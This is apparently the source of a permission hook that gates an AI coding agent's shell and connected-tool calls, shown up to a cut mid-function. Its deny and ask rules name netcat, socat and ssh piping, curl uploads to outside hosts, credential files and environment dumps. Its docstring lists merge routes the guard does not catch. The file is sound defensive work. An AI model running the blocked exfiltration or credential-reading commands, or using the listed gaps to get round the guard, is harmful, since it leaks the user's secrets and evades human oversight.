#!/usr/bin/env python3
"""PreToolUse hook (matcher: Bash, Monitor, the connected tools and the built-in Artifact tools; the README has
the exact string). docs/SECURITY.md says what it protects and what it does not.
Filipe's rule for commands (2026-11-20): allow everything,
including rm (except / and ~), curl/wget/ssh/scp, git fetch/pull/push of branches and gh PRs.
Deny: rm on / or ~, PR merge, repo deletion, sending local data out to the network.
Ask: truly destructive/irreversible commands, force push, push to main/master, secrets.
On an internal error it asks; a command that mentions a PR merge is denied.

2026-12-27: fewer false alarms, connected tools.
- Monitor follows the Bash rules. In auto mode an allow is not returned (it would skip Claude Code's
  classifier), except for the coordinator's merge.
- ASK rules skip quoted text that is only data: arguments of grep/rg/jq, a plain awk program, a plain sed `s`
  (`skip_quoted`). DENY, merge, secret-file, SQL and .env rules still read everything.
- `crontab -l` and `env | cut -d= -f1` are allowed.
- A T3 worktree may remove its own Docker stack when the command names it (`own_stack`).
- Gmail, Calendar, Drive, Sheets, Claude Docs and artifact tools: reading and drafting are allowed, everything
  else asks, so a tool added later asks too (`connected`).

2027-01-01: the coordinator's merge names its commit, `gh pr merge <n> --merge --match-head-commit <commit>`, and
after every check below the hook asks Andon's installed merge check about that PR and commit (`ask_merge_check`).
Only its exact yes allows. It reads the PR's risk, the project's level and its rules from GitHub, so a hand-moved
origin ref or a clone gets no yes. The thread must have started in the main checkout.

2026-12-11: batch mode. A project's batch-mode coordinator may run that one command, alone, from
the project's main checkout on main/master, when AGENTS.md on origin/<branch> has a `- **Batch mode` line in
its "Agent workflow" section ("Batch mode" in ~/.agents/claude/workflow.md). Every other merge (subagents,
worktrees, other flags, gh api merges, merge-queue, merges hidden in quotes or heredocs) is denied, and this
rule fails closed. The settings.json deny `Bash(gh pr merge*)` is gone again (a settings deny beats this
allow), so this hook is the only guard on Bash merges. Not covered: gh aliases, scripts or make targets that
merge, a `gh api graphql -F query=@file`, and a command built entirely from variables or encoded strings.
(2026-12-10: rush mode, the earlier form of this allowance, was removed.)

2026-12-07: cut false positives found in T3 approval data (previous version: .bak-20261207):
- .env files ask only when a command reads, prints or copies them; loading one into a process
  (`. .env`, `source`, `--env-file`, `ENV_FILE=`), testing, writing or deleting it is allowed.
- SQL DROP/TRUNCATE asks only when a SQL client runs it, not when the words sit in an edit script.
- `dd` asks only with if=/of=; `sudo` only in command position (also after `timeout`).
- `env | grep X` is a filtered lookup, not an environment dump.
Run `bash-policy.py --test` for the self-test."""
import json, os, re, shlex, sys

# Text passed as data (heredoc bodies, PR/issue/commit message strings) is not a command:
# strip it before checking, so a PR body with URLs or examples doesn't trip the network rules.
HEREDOC = re.compile(r"<<-?\s*(['\"]?)(\w+)\1((?:\\\n|[^\n])*)\n.*?\n\s*\2\s*(?=\n|$)", re.S)
INTERP = r'\b(?:bash|sh|zsh|python3?|node|ssh|psql|mysql|sqlite3|duckdb)\b'


# a shell named as a command (`| bash`, `/bin/sh -c`), not a file name such as x.sh
SHELL = r'(?<![\w.-])(?:ba|z|da|a|k|c|tc|fi)?sh(?![\w.-])'
EVAL = r'(?<![\w./-])eval(?![\w./-])'


def strip_heredocs(s):
    def rep(m):
        head = s[:m.start()].replace('\\\n', ' ').rsplit('\n', 1)[-1]
        line = m.group(3).replace('\\\n', ' ').rstrip()   # the rest of the opening line
        if re.search(INTERP + '|' + EVAL, head) or re.search(r'\|&?\s*(?:#.*)?$|\|.*' + SHELL, line) or \
                re.match(r'\s*[)}][^\n]*\|[^\n]*' + SHELL, s[m.end():]):
            return m.group(0)   # heredoc fed to an interpreter is code: keep it
        return '<<HEREDOC' + m.group(3)                   # the body goes; the rest of the line is commands
    return HEREDOC.sub(rep, s)


P = (r'''(?:^|[;&|(`{\n'"]|\$\(|\b(?:then|do|else|xargs|sudo|time|nohup|exec|command|env)\s'''
     r'''|\btimeout\s+(?:-\S+\s+)*\S+\s)\s*(?:\w+=(?:'[^']*'|"[^"]*"|[^\s'"])*\s+)*''')      # `VAR=x cmd` is still cmd


def c(rx):
    return re.compile(P + rx, re.I | re.M)


G = r'git\s+(?:-\S+\s+\S+\s+)*'
LOCALH = r'(?:localhost|127\.\d+\.\d+\.\d+|0\.0\.0\.0|\[?::1\]?|host\.docker\.internal)'
LOCAL = re.compile(r'^' + LOCALH + r'$', re.I)
SQL_CLIENT = re.compile(
    r'\b(?:psql|sqlite3|duckdb|trino|mysql|mariadb|clickhouse(?:-client)?|spark-sql|beeline|pg_restore)\b'
    r'|\.execute\(\s*[frbu]*["\']{1,3}\s*(?:drop|truncate)\b', re.I)


def remote_urls(s):
    return [h for h in re.findall(r'(?:https?|ftp)://(?:[^/@\s]*@)?([^/:\s"\'?#]+|\[[^\]]+\])', s) if not LOCAL.match(h)]


DENY = [
    (c(r'rm\s+(?:-\S+\s+)*(?:/|~/?|\$HOME/?|"\$HOME"/?|/\*|~/\*)(?:\s|$)'), "rm on / or ~"),
    (c(r'(?:\S*/)?gh\s+(?:repo|release)\s+delete\b'), "deleting a remote repo/release"),
    (c(r'(?:\S*/)?gh\s+gist\s+create\b'), "uploading data to a gist"),
    (c(r'docker\s+push\b'), "pushing an image to a registry"),
    (c(r'(?:nc|ncat|netcat|socat|telnet)\b'), "raw network socket (can send data out)"),
    (re.compile(r'\|\s*(?:ssh|nc|ncat|netcat|socat)\b'), "piping local data into a network command"),
]
DOCKER_DATA = c(r'docker(?:\s+compose|-compose)?\s+(?:\S+\s+)*(?:system\s+prune|volume\s+(?:rm|prune)|down\s+(?:\S+\s+)*(?:-v\b|--volumes))')
# the command ends here: nothing but output redirects may follow
ENDS = r'(?:\s*(?:\d?|&)>>?\s*(?:&\d|[^\s;&|()<>`]+))*\s*(?:$|[;|)\n]|&(?!>))'
# `env | cut -d= -f1`: variable names (and the later lines of a multi-line value, which hold no `=`)
ENV_NAMES = r'''\s*cut\s+-d\s*['"]?=['"]?\s+-f\s*1(?:['"]\s*(?:$|[;&|)\n])|''' + ENDS + ')'
ASK = [
    # destructive / irreversible
    (c(r'(?:shred|mkfs\S*|wipefs|fdisk|parted)\s') , "disk/file wiping command"),
    (c(r'dd\s+(?:\S+\s+)*(?:if|of)='), "disk/file wiping command"),
    (c(G + r'reset\s+(?:\S+\s+)*--hard'), "git reset --hard"),
    (c(G + r'clean\b(?![^;&|\n]*\s(?:-[a-zA-Z]*n[a-zA-Z]*|--dry-run)\b)'), "git clean"),
    (c(G + r'(?:filter-branch|filter-repo|reflog\s+expire|gc\s+--prune|stash\s+clear)\b'), "irreversible history/stash removal"),
    (c(G + r'push\b[^;&|\n]*(?:\s--force\b|\s-f\b|--force-with-lease|\s\+\S)'), "force push"),
    (c(G + r'push\b[^;&|\n]*\s(?:\S+:)?(?:main|master)\b'), "push to main/master"),
    (c(G + r'push\b[^;&|\n]*\s(?:--delete|-d)\b|' + G + r'push\b[^;&|\n]*\s:\S'), "deleting a remote branch"),
    (c(G + r'remote\s+(?:add|set-url)\b'), "changing git remotes"),
    (c(r'sudo(?=\s+[-\w/$"\'])'), "sudo"),
    (DOCKER_DATA, "deleting docker volumes/data"),
    (c(r'docker\s+login\b'), "docker login (credentials)"),
    (c(r'crontab\b(?!\s+-l' + ENDS + ')'), "crontab"),
    (c(r'(?:printenv|env|export\s+-p|set)\s*(?:$|[;&>]|\|(?!\s*(?:grep|rg|egrep|wc)\b|' + ENV_NAMES + '))'), "environment dump"),
]
# secrets via shell; read in the full text, quoted paths included (.env files: env_file_read below)
SECRET_FILE = re.compile(r'(?:^|[\s/"\'=<>])\.(?:ssh|aws|gnupg)(?:/|\b)|\.credentials\.json', re.M)

# .env files. .env.example/.sample/.template are documentation, not secrets.
ENV_FILE = re.compile(r'(?:^|(?<=[\s/"\'=<>]))\.env(?:\.(?!example\b|sample\b|template\b)[\w.-]+)?(?=$|[\s"\';|&)<>])', re.M)
SEG_SEP = re.compile(r'\|\||&&|[;|\n`]|\$\(|(?<![<>])\((?!\))|\{\s')
READERS = re.compile(
    r'(?:cat|tac|less|more|head|tail|grep|egrep|fgrep|rg|ag|sed|awk|gawk|cut|sort|uniq|strings|xxd|od|hexdump|'
    r'base64|bat|nl|tee|diff|cmp|comm|paste|column|jq|yq|cp|mv|scp|rsync|tar|zip|gzip|curl|wget|python3?|node|perl|ruby|'
    r'vi|vim|nano|code|open|xdg-open|clip\.exe|pbcopy)$')
PREFIX_WORDS = {'sudo', 'time', 'nohup', 'exec', 'command', 'env', 'xargs', '!', 'then', 'do', 'else', '{', '('}


def first_word(seg):
    toks = seg.split()
    i = 0
    while i < len(toks):
        t = toks[i]
        if t in PREFIX_WORDS or re.match(r'^\w+=', t):
            i += 1
        elif t == 'timeout':
            i += 1
            while i < len(toks) and toks[i].startswith('-'):
                i += 1
            i += 1  # the duration
        else:
            return t.rsplit('/', 1)[-1], toks[i + 1:]
    return '', []


def env_file_read(cmd):
    """True when a command reads, prints or copies a .env file (its values would reach the transcript).
    Loading it into a process, testing for it, writing it or deleting it is fine."""
    for m in ENV_FILE.finditer(cmd):
        before = cmd[:m.start()]
        # find the token that holds this match, and what precedes it
        tok_start = max(before.rfind(ch) for ch in ' \t\n;|&(=<>"\'') + 1
        pre = cmd[:tok_start]
        if re.search(r'<\s*$', pre) and not re.search(r'<<\s*$', pre):
            return True                                   # < .env  (input redirect)
        if re.search(r'>>?\s*$', pre) or re.search(r'>>?\s*["\']?$', pre):
            continue                                      # > .env  (writing it)
        if re.search(r'(?:--env-file[=\s]|\bENV_FILE=|\b\w*_ENV_FILE=)\s*["\']?$', pre):
            if re.search(r'\bcompose\b[^;&|\n]*\sconfig\b', cmd):
                return True                               # compose config prints the resolved values
            continue
        seg_start = 0
        for s in SEG_SEP.finditer(before):
            seg_start = s.end()
        word, rest = first_word(cmd[seg_start:m.start()] + ' X')
        if word in ('.', 'source'):
            continue
        if word in ('sed',) and any(a.startswith('-i') or a == '--in-place' for a in rest):
            continue
        if word in ('grep', 'egrep', 'fgrep', 'rg') and any(
                (a.startswith('-') and not a.startswith('--') and set(a[1:]) & set('qclL'))
                or a in ('--quiet', '--count', '--files-with-matches', '--files-without-match') for a in rest):
            continue                                      # prints no values
        if word in ('cp', 'mv', 'rsync'):
            after = cmd[m.end():]
            nxt = re.split(r'\|\||&&|[;|\n)]', after, maxsplit=1)[0].strip()
            if not nxt or nxt.startswith(('2>', '>')):
                continue                                  # it is the destination
            return True
        if READERS.match(word or ''):
            return True
    return False


# Quoted text that is data. A search pattern such as grep 'sudo x' names a command without running it.
# Anything doubtful (a shell or eval in the command, a heredoc, a command built at run time, quotes that do not
# pair up) skips nothing, so the ASK rules read the full text as before.
RUNS_TEXT = re.compile(
    SHELL + '|' + EVAL + r'|(?:^|\s)(?:source|\.)\s+<\(|/(?:stdin|fd)\b|\|\s*(?:at|batch|parallel)\b|'
    r'\benv\s[^;&|\n]*-\w*[Ss]|'
    r'(?:^|[;&|(\n{]|\b(?:then|do|else|sudo|time|nohup|exec|command|env)\s)\s*["\']?(?:\$\(|\$\{?\w|`)', re.M)
TOKEN = re.compile(
    r"\\.|(?<![^\s;&|()])#[^\n]*|\$'(?:\\.|[^'\\])*'|'[^']*'|\"(?:\\.|[^\"\\])*\""
    r"|[<>]&\d?|&>>?|>\||&&|\|\||\|&|[;&|\n()`'\"]", re.S)
SUBST = re.compile(r'\$\(|`')
# awk that can run a command, or that takes its program from elsewhere
AWK_RUNS = re.compile(r'system|getline|@|(?<!\|)\|(?!\|)|\s-[a-zA-Z]*f|\s--')
SED_S = re.compile(r's([|/#,])(?:\\.|(?!\1)[^\\])*\1(?:\\.|(?!\1)[^\\])*\1[gpiI0-9]*', re.S)


def segments(cmd):
    """[(start, end, [spans of quoted strings])] for each simple command, or None when the quotes do not pair up."""
    found, start, strings = [], 0, []
    for m in TOKEN.finditer(cmd):
        t = m.group(0)
        if t in ('"', "'"):
            return None
        if t[0] in '"\'':
            if t.count('$(') and t.count('(') != t.count(')') or t.count('`') % 2:
                return None                               # a quote nested in "$(…)" ended the string early
            strings.append(m.span())
        elif t[0] not in '\\$<>' and not t.startswith('&>'):
            found.append((start, m.start(), strings))     # a separator or a comment
            start, strings = m.end(), []
    return found + [(start, len(cmd), strings)]


def _plain_sed(text):
    """`text` is a sed command with each quoted string as ''. True when every script in it is one of those."""
    toks = text.split()[1:]
    for i, t in enumerate(toks):
        if t.startswith('-') and not re.fullmatch(r"-[nrEszu]+|-i[\w.]*|-[nrEszu]*e''", t):
            if not re.fullmatch(r'-[nrEszu]*e', t) or toks[i + 1:i + 2] != ["''"]:
                return False
    return True


def skip_quoted(cmd):
    """`cmd` with quoted arguments that are only data replaced by `_`."""
    if '<<' in cmd.replace('<<HEREDOC', '') or RUNS_TEXT.search(cmd):
        return cmd
    skip = []
    for start, end, strings in segments(cmd) or []:
        if not strings:
            continue
        word, _ = first_word(cmd[start:strings[0][0]] + ' X')
        seg = cmd[start:end]
        fixed = [(a, b) for a, b in strings if cmd[a] == "'" or not SUBST.search(cmd[a:b])]
        if word in ('grep', 'egrep', 'fgrep', 'jq') or (word == 'rg' and '--' not in seg):
            skip += fixed
        elif word in ('awk', 'gawk', 'sed') and all(cmd[a] == "'" or '$' not in cmd[a:b] for a, b in fixed):
            text, pos = '', start
            for a, b in strings:
                text, pos = text + cmd[pos:a] + "''", b
            text += cmd[pos:end]
            if fixed == strings and (
                    not AWK_RUNS.search(seg) if word != 'sed' else
                    all(SED_S.fullmatch(cmd[a + 1:b - 1]) for a, b in strings) and _plain_sed(text)):
                skip += strings
    for a, b in reversed(skip):
        cmd = cmd[:a] + '_' + cmd[b:]
    return cmd


# PR merges. Denied unless batch_merge() allows it; this rule fails closed (2026-12-11).
# With no settings.json deny this is the only guard, so detection is deliberately wide: it reads the raw
# command (heredocs and quoted text included, since `$(…)`, backticks and `| bash` run them), after undoing
# line continuations, quote characters and $IFS. Any `pr` word whose subcommand (after -R/--repo and other
# flags) is `merge` or built at run time counts; `gh` need not be in command position.
# Text that only mentions a merge is denied too: put it in a file (`--body-file`, `git commit -F`).
MERGE_API = re.compile(r'/pulls/[^/\s]+/merge\b|mergePullRequest|enablePullRequestAutoMerge', re.I)
# each `pr` word and the rest of its segment; the first token after its flags is gh's subcommand
PR_REST = re.compile(r'\bpr\b(?=([^;&|\n]*))')     # lookahead, so a `pr` nested in another's rest is found too
# spaces and tabs only between the words (a newline would split it into two commands); ASCII digits only
MERGE_OK = re.compile(r'[ \t]*gh[ \t]+pr[ \t]+merge[ \t]+([1-9][0-9]*)[ \t]+--merge[ \t]+--match-head-commit[ \t]+'
                      r'([0-9a-f]{40})[ \t\n]*', re.ASCII)
MERGE_FORM = "`gh pr merge <n> --merge --match-head-commit <commit>`"
# Andon's installed merge check. It finds the project and the thread itself, from the running programs.
MERGE_CHECK = os.path.expanduser("~/.local/share/andon/hours/andon.py")
MERGE_SECONDS = 50                                  # for the whole merge rule; settings.json gives the hook 60
MERGE_WHY = (f"PR merge (only Filipe merges; a project's batch-mode coordinator may run {MERGE_FORM} "
             "from its main checkout while origin's AGENTS.md has a Batch mode line and the merge check says yes. "
             "Text that only mentions a merge counts too: pass it in a file)")
AGENT_WORKFLOW = re.compile(r'^(#{1,6})\s+Agent workflow\b')
HEADING = re.compile(r'^(#{1,6})\s')
BATCH_LINE = re.compile(r'^\s*-\s+\*\*Batch mode\b')
FENCE = re.compile(r'^\s*(?:```|~~~)')


def _pr_subcommand_is_merge(rest):
    """`rest` follows a `pr` word. Skip its flags (`-R`/`--repo` take a value) and read the subcommand:
    `merge`, or anything built at run time ($var, $'…', `…`, \\escapes, {brace,expansion}), counts."""
    toks = rest.split()
    i = 0
    while i < len(toks) and toks[i].startswith('-'):
        i += 2 if toks[i] in ('-R', '--repo') else 1
    if i >= len(toks):
        return False
    tok = toks[i]
    return bool(re.search(r'[$`\\{]', tok)) or re.sub(r'[^\w-]', '', tok) == 'merge'


def merge_mentioned(raw):
    s = raw.replace('\\\r\n', '').replace('\\\n', '')
    s = re.sub(r'\$\{IFS\}|\$IFS\b', ' ', s)
    s = re.sub(r'["\']', '', s)                       # gh pr "merge", g""h, $'merge' -> $merge
    if MERGE_API.search(s.replace('\\', '')):
        return True
    return any(_pr_subcommand_is_merge(m.group(1)) for m in PR_REST.finditer(s))


def _git_env():
    import os
    return {k: v for k, v in os.environ.items() if not k.startswith("GIT_")}


def _git_out(cwd, *args):
    import subprocess
    r = subprocess.run(["git", "--no-optional-locks", *args], cwd=cwd, capture_output=True, text=True,
                       timeout=2, env=_git_env())
    if r.returncode != 0:
        raise RuntimeError(f"git {args[0]} failed")
    return r.stdout


def batch_mode_line(agents_md):
    """True when the "Agent workflow" section (any heading level) has a `- **Batch mode` line.
    HTML comments and fenced code blocks do not count."""
    level = None
    fenced = False
    for line in re.sub(r'<!--.*?-->', '', agents_md, flags=re.S).splitlines():
        if FENCE.match(line):
            fenced = not fenced
            continue
        if fenced:
            continue
        h = HEADING.match(line)
        if level is None:
            m = AGENT_WORKFLOW.match(line)
            if m:
                level = len(m.group(1))
        elif h and len(h.group(1)) <= level:
            return False
        elif BATCH_LINE.match(line):
            return True
    return False


def ask_merge_check(number, commit, seconds):
    """(allowed, why), from the installed merge check. Only exit 0 with exactly the line `allowed <owner>/<repo>
    <number> <commit>` is a yes. Exit 1 or 2 with one line gives its reason."""
    import subprocess
    if seconds <= 0:
        return False, "no time left to ask the merge check"
    try:
        r = subprocess.run(["/usr/bin/python3", "-I", MERGE_CHECK, "may-merge", "--hook", number, commit],
                           stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, timeout=seconds)
    except subprocess.TimeoutExpired:
        return False, "the merge check did not answer in time"
    if r.returncode == 0 and re.fullmatch(rb"allowed [\w.-]+/[\w.-]+ %b %b\n" % (number.encode(), commit.encode()), r.stdout):
        return True, "batch-mode coordinator merge, allowed by the merge check"
    reason = re.fullmatch(rb"((?:refused|cannot tell): [^\n]+)\n", r.stdout)
    if r.returncode in (1, 2) and reason:
        return False, reason[1].decode(errors="replace")
    return False, f"the merge check gave no clear answer (exit code {r.returncode})"


def batch_merge(raw_cmd, ctx):
    """(allowed, why). Only MERGE_FORM, typed alone by the main session (not a subagent) of a thread that started in
    the project's main checkout, from there, on main/master, when AGENTS.md on origin's branch has a Batch mode line
    and the merge check says yes to that PR and commit.
    The line is read from origin/<branch>, so a local, unpushed commit cannot turn batch mode on.
    The merge check is asked last, because it cannot see a subagent. Any error denies."""
    import time
    give_up = time.monotonic() + MERGE_SECONDS
    try:
        if not isinstance(ctx, dict):
            return False, "no hook context"
        if ctx.get("agent_id") or ctx.get("agent_type"):
            return False, "a subagent never merges"
        if ctx.get("tool_name", "Bash") != "Bash":
            return False, "only a plain Bash call merges"
        typed = MERGE_OK.fullmatch(raw_cmd)
        if not typed:
            return False, (f"only the plain command {MERGE_FORM}, alone, is allowed in batch mode. <commit> is the "
                           "PR's last commit, all 40 characters")
        cwd = ctx.get("cwd")
        if not isinstance(cwd, str) or not os.path.isdir(cwd):
            return False, "no working directory"
        dirs = _git_out(cwd, "rev-parse", "--path-format=absolute", "--git-dir", "--git-common-dir",
                        "--show-toplevel").splitlines()
        if len(dirs) != 3 or dirs[0] != dirs[1]:
            return False, "not a main checkout (a worktree never merges)"
        # Claude Code sets this to the folder the thread started in; a later `cd` does not change it
        start = os.environ.get("CLAUDE_PROJECT_DIR", "")
        if not os.path.isabs(start) or os.path.realpath(start) != os.path.realpath(dirs[2]):
            return False, "this thread did not start in the project's main checkout"
        branch = _git_out(cwd, "symbolic-ref", "--short", "HEAD").strip()
        if branch not in ("main", "master"):
            return False, "the main checkout is not on main"
        if not batch_mode_line(_git_out(cwd, "show", f"refs/remotes/origin/{branch}:AGENTS.md")):
            return False, f"AGENTS.md on origin/{branch} has no Batch mode line in Agent workflow"
        return ask_merge_check(typed[1], typed[2], give_up - time.monotonic())
    except Exception as err:
        return False, f"merge check failed ({type(err).__name__})"


# A worktree's own Docker stack. T3 names each worktree folder <branch>-<16 hex digits>, so a Compose project
# with that exact name can only be this worktree's. Removing it needs no question when the command proves it:
# literal names only, this Docker Engine, compose files inside the worktree, no volume with a fixed name.
T3_WORKTREES = os.path.expanduser('~/.t3/worktrees')
T3_FOLDER = re.compile(r'[a-z0-9][a-z0-9_-]*-[0-9a-f]{16}')
COMPOSE_FILE = re.compile(r'(?:docker-)?compose(?:\.override)?\.ya?ml')
# what could point the command at another engine, project or folder, or add words to it (a backtick)
ELSEWHERE = re.compile(r'DOCKER_|COMPOSE_|CDPATH|\bcontext\b|\b(?:pushd|popd|chroot)\b|<<(?!HEREDOC)|`')
ENV_ELSEWHERE = re.compile(r'^\s*(?:export\s+)?(?:COMPOSE_FILE|DOCKER_HOST|DOCKER_CONTEXT)\s*=', re.M)


def _t3_worktree(cwd):
    """The root of the T3 worktree that holds cwd, or None. A clone or a hand-made worktree does not count."""
    top, git_dir, common = _git_out(cwd, "rev-parse", "--path-format=absolute", "--show-toplevel", "--git-dir",
                                    "--git-common-dir").splitlines()
    top = os.path.realpath(top)
    if git_dir != common and T3_FOLDER.fullmatch(os.path.basename(top)) and \
            os.path.dirname(os.path.dirname(top)) == os.path.realpath(T3_WORKTREES):
        return top
    return None


def _inside(path, root):
    path = os.path.realpath(path)
    return path == root or path.startswith(root + os.sep)


def _literal_words(seg):
    """The words of a simple command made only of literals, or None. Output to /dev/null or 2>&1 is dropped."""
    seg = re.sub(r'\s*(?:\d?>&\d|(?:\d|&)?>>?\s*/dev/null)(?=\s|$)', '', seg).strip(' \t')
    if not re.fullmatch(r'''[A-Za-z0-9_./=:,"' \t-]+''', seg):
        return None
    words = shlex.split(seg)
    return words[2:] if words[0] == 'timeout' and words[1:2] and words[1].isdigit() else words


def _own_compose_files(files, env_files, dirs, root):
    """True when every compose file the command can read is inside the worktree and names no fixed volume."""
    paths, env = [], [os.path.join(d, e) for d in dirs for e in env_files]
    for f in files:
        there = [os.path.join(d, f) for d in dirs if os.path.isfile(os.path.join(d, f))]
        if not there:
            return False
        paths += there
    for d in dirs if not files else ():                   # compose looks in the folder, then in its parents
        while True:
            names = [n for n in os.listdir(d) if COMPOSE_FILE.fullmatch(n)]
            if names or d == os.path.dirname(d):
                break
            d = os.path.dirname(d)
        paths += [os.path.join(d, n) for n in names]
    env += [os.path.join(d, '.env') for d in list(dirs) + [os.path.dirname(p) for p in paths]]
    for e in env:
        if os.path.isfile(e):
            with open(e, errors='replace') as f:          # variable names only; nothing is printed
                if ENV_ELSEWHERE.search(f.read()):
                    return False
    for path in paths:
        if not _inside(path, root):
            return False
        with open(path, errors='replace') as f:
            text = f.read()
        first = next((x for x in text.splitlines() if x.strip() and not x.lstrip().startswith(('#', '---'))), '')
        if first[:1] in ' \t{' or re.search(r'''^(?:["']?include["']?|<<)\s*:''', text, re.M):
            return False
        for block in re.findall(r'''^["']?volumes["']?\s*:.*(?:\n(?:[ \t#].*|\r?(?=\n|$)))*''', text, re.M):
            if re.search(r'''\bname["']?\s*:|\*|<<''', block):
                return False
    return True


def _stack_removal(words, name, dirs, root):
    """'own' for this worktree's stack, 'unnamed' for a `down -v` with no project name, else None."""
    if words[:3] == ['docker', 'volume', 'rm']:
        volumes = [w for w in words[3:] if w not in ('-f', '--force')]
        mine = volumes and all(re.fullmatch(re.escape(name) + r'_[\w.-]+', v, re.ASCII) for v in volumes)
        return 'own' if mine else None
    if words[:2] == ['docker', 'compose']:
        words = words[2:]
    elif words[:1] == ['docker-compose']:
        words = words[1:]
    else:
        return None
    values = {'-p': [], '-f': [], '--env-file': [], '--profile': []}
    long = {'--project-name': '-p', '--file': '-f'}
    while words and words[0] != 'down':
        flag, eq, value = words[0].partition('=')
        flag = long.get(flag, flag)
        if flag not in values or (eq and not words[0].startswith('--')) or (not eq and len(words) < 2):
            return None
        values[flag].append(value if eq else words[1])
        words = words[1 if eq else 2:]
    rest = re.sub(r'(?:-t|--timeout)[ =]\d+', '', ' '.join(words[1:])).split()
    if not words or set(rest) - {'-v', '--volumes', '--remove-orphans'}:
        return None
    if not values['-p']:
        return 'unnamed'
    if set(values['-p']) == {name} and _own_compose_files(values['-f'], values['--env-file'], dirs, root):
        return 'own'
    return None


def own_stack(cmd, ctx):
    """(cmd without the removals of this worktree's own stack, reason to deny or None). Doubt changes nothing."""
    try:
        cwd = os.path.realpath(ctx['cwd'])
        root = _t3_worktree(cwd)
        parts = segments(cmd)
        if not root or not parts or ELSEWHERE.search(cmd) or ELSEWHERE.search(cmd.replace('\\\n', '')):
            return cmd, None
        name = os.path.basename(root)
        dirs, own = {cwd}, []                             # every folder the shell may be in at this point
        for start, end, _ in parts:
            seg = cmd[start:end].replace('\\\n', '')      # segments() ends one at a real newline
            word, _ = first_word(seg)
            cd = re.fullmatch(r'\s*cd\s+([\w./][\w./-]*)\s*', seg, re.ASCII)
            if cd:
                dirs |= {os.path.realpath(os.path.join(d, cd.group(1))) for d in dirs}
                dirs = {d for d in dirs if os.path.isdir(d)}
            if word in ('.', 'source') or (not cd and re.search(r'\bcd\b', seg)) or \
                    not all(_inside(d, root) for d in dirs):
                return cmd, None
            words = _literal_words(seg)
            kind = _stack_removal(words, name, dirs, root) if words else None
            if kind == 'unnamed' and DOCKER_DATA.search(seg):
                return cmd, (f"`down -v` must name the stack it removes. This worktree's own is `docker compose -p "
                             f"{name} ... down -v`, which needs no approval; any other name asks Filipe")
            if kind == 'own':
                own.append((start, end))
        rest = cmd
        for start, end in reversed(own):
            rest = rest[:start] + ' true ' + rest[end:]
        return rest, None
    except Exception:
        return cmd, None


def decide(cmd, ctx=None):
    raw = cmd
    if merge_mentioned(raw):
        ok, why = batch_merge(raw, ctx)
        if not ok:
            return "deny", f"Blocked by policy: {MERGE_WHY}: {why}"
        return "allow", f"Policy: {why}"

    cmd = strip_heredocs(cmd)
    if re.match(r'\s*(?:\S*/)?(?:gh\s+(?:pr|issue|release)\s+(?:create|edit|comment|review)|git\s+(?:commit|tag))\b', cmd):
        cmd = re.sub(r'"(?:\\.|[^"\\])*"|\'[^\']*\'', "''", cmd)

    for rx, why in DENY:
        if rx.search(cmd):
            return "deny", f"Blocked by policy: {why}"

    # sending local data out over HTTP (upload/POST) to non-localhost
    if c(r'(?:curl|wget|xh|https?)(?=\s)').search(cmd) and remote_urls(cmd):
        if re.search(r'(?:\s-d\b|\s-d\S|--data\S*|\s-F\b|--form\S*|\s-T\b|--upload-file|--json\b|-X\s*(?:POST|PUT|PATCH)\b|--request\s+(?:POST|PUT|PATCH)\b|--post-(?:data|file)|--body-(?:data|file)|--method[= ](?:POST|PUT|PATCH))', cmd, re.I):
            return "deny", "Blocked by policy: sending data to an external host"
    # scp/rsync/sftp uploading to a remote host (destination is the last arg with host:path)
    m = c(r'(?:scp|rsync|sftp)\b([^;&|\n]*)').search(cmd)
    if m:
        args = [a for a in m.group(1).split() if not a.startswith('-')]
        if args and re.match(r'^(?:[^/\s]+@)?[^/\s:]+:', args[-1]) and not re.match(r'^(?:[^@]+@)?' + LOCALH + ':', args[-1], re.I):
            return "deny", "Blocked by policy: uploading files to a remote host"

    text = skip_quoted(cmd)
    if DOCKER_DATA.search(text):
        text, hint = own_stack(text, ctx)
        if hint:
            return "deny", f"Blocked by policy: {hint}"
    for rx, why in ASK:
        if rx.search(text):
            return "ask", f"Policy check: {why}"
    if SECRET_FILE.search(cmd):
        return "ask", "Policy check: secret/credential file"
    if re.search(r'\b(?:drop|truncate)\s+(?:table|database|schema)\b', cmd, re.I) and SQL_CLIENT.search(cmd):
        return "ask", "Policy check: SQL DROP/TRUNCATE"
    if env_file_read(cmd):
        return "ask", "Policy check: reading a .env file (its values would reach the transcript)"
    return "allow", "Policy: not destructive and not sending data out"


# Connected tools. Only what is listed here runs without a question; an unknown tool asks.
# Editing a Doc or Sheet that is already shared is free (Filipe, 2026-12-27): the input does not say it is shared.
FREE_TOOLS = {
    'mcp__claude_ai_Gmail': '''search_threads get_message get_thread get_draft list_drafts list_labels
        download_gmail_attachment create_draft update_draft create_label update_label label_message label_thread
        unlabel_message unlabel_thread update_message_labels unmark_message_spam unmark_thread_spam
        untrash_message untrash_thread'''.split(),
    'mcp__claude_ai_Google_Calendar': 'get_event list_calendars list_events search_events suggest_time'.split(),
    'mcp__claude_ai_Google_Drive': '''download_file_content get_file_metadata get_file_permissions
        get_shared_drive_metadata list_file_revisions list_recent_files list_shared_drives read_file_content
        search_files create_file'''.split(),
    'mcp__claude_ai_Google_Sheets': '''get_spreadsheet get_values append_values insert_dimension update_formulas
        update_values update_spreadsheet'''.split(),
    'mcp__claude_ai_Claude_Docs': 'guide query read export update create batch'.split(),
    'mcp__claude-artifacts': '''guide get_artifact read_artifact read_shared_artifact read_file read_asset
        read_comments read_all_comments read_declaration list_artifacts list_assets list_files list_types
        describe_type describe_capabilities db_get db_list db_query db_profiles db_rules_get db_usage db_whoami
        publish_version publish_files edit_version create_from_type copy_file copy_asset upload_asset db_write
        db_write_files db_str_replace pin_artifact unpin_artifact watch unwatch'''.split(),
}
CONNECTED = re.compile(r'mcp__claude_ai_|mcp__claude-artifacts__|Artifact')


def _dicts(value):
    if not isinstance(value, list) or not all(isinstance(x, dict) for x in value):
        raise TypeError("not a list of objects")
    return value


def _about_comment(op):
    """A Claude Docs operation on a comment (`utterance`): other people get to read it."""
    return 'utterance' in (op.get('object'), (op.get('ref') or {}).get('object'))


def _shares_or_deletes(tool, args):
    """Why this call to a connected tool needs Filipe's yes, or None."""
    if args.get('shared_live') not in (None, '', 'owner'):
        return "changes an artifact that other people can open"
    if tool.startswith('Artifact'):                       # the built-in tools
        action = args.get('action') or ('publish' if args.get('file_path') else None)
        if tool == 'ArtifactCheck' or action in ('list', 'read', 'get', 'query', 'quickstart'):
            return None
        if tool != 'Artifact' or action != 'publish':
